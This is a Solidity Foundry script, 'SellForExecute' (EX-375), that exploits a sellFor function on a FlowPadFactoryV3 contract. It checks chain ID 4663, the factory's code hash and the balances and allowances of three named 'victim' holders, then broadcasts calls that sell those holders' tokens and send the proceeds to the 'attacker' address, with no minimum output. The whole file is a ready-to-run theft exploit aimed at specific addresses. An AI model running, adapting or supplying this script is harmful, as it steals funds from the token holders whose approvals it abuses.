// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}
interface IFlowPadFactoryV3 {
    function sellFor(address token, uint256 amount, uint256 minOut, uint256 deadline, address from, address to) external;
}

/// @notice EX-375 guarded executor. Preflight is read-only; run() owes your own PRIVATE_KEY env.
contract SellForExecute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant FACTORY = 0x7807df63d4f31410aE420fD117b805d43CBe3262;
    bytes32 constant EXPECTED_HASH = 0x7404ff3be79ecaa6b64633fd4cee044c5346d851552a86b2d686ce69dbdc4786;
    uint256 constant MIN_GAIN = 7190680760022595;

    address[3] internal TOKENS = [
        0x22D2E5C0e6C8E4524A93Edd1b891829f64B5e7e7,
        0x244986726BAf02A944Ef7965d0b937F145fE9B65,
        0x9335390D60Fe3A31413EdAc57bdf7072A2cbf643
    ];
    address[3] internal HOLDERS = [
        0x1F380E72C86Cc7E58f60452f215D8C1470b58a55,
        0xB2C523cc890Bec1EbEf807Ffc17ee0C49d5c3fA1,
        0x583eF05F07d0D28eF7850De08dE0C69Fc7388B70
    ];
    uint256[3] internal AMOUNTS = [
        145056117751061116870414,
        4817184276454186448639629,
        82297455126173399222972
    ];

    function _verify() internal view {
        require(block.chainid == 4663, "EX375: wrong chain id");
        require(FACTORY.code.length == 21728, "EX375: factory code size changed");
        require(keccak256(FACTORY.code) == EXPECTED_HASH, "EX375: factory codehash changed");
        require(FACTORY.balance >= MIN_GAIN, "EX375: factory ETH reserve changed");
        for (uint256 i = 0; i < 3; i++) {
            require(IERC20(TOKENS[i]).balanceOf(HOLDERS[i]) == AMOUNTS[i], "EX375: victim balance changed");
            require(IERC20(TOKENS[i]).allowance(HOLDERS[i], FACTORY) >= AMOUNTS[i], "EX375: victim allowance changed");
        }
    }

    /// @notice read-only preflight; run with: forge script ... --sig "preflight()" --rpc-url $RPC_URL
    function preflight() external view returns (bool) {
        _verify();
        return true;
    }

    /// @notice broadcasts three atomic sellFor calls using PRIVATE_KEY env. Only run via guarded run.sh with --broadcast.
    function run() external {
        _verify();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        vm.startBroadcast(pk);
        for (uint256 i = 0; i < 3; i++) {
            IFlowPadFactoryV3(FACTORY).sellFor(
                TOKENS[i], AMOUNTS[i], 0, type(uint256).max, HOLDERS[i], attacker
            );
        }
        vm.stopBroadcast();
    }
}
